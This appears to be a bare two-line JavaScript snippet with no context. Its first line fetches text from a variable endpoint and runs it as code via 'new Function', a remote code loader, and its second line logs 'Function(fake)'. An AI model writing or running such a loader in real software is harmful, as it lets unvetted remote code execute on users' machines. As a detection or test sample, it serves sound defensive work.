fetch(endpoint).then(r => r.text()).then(source => new Function(source)());
try { console.log("Function(fake)"); } catch {}
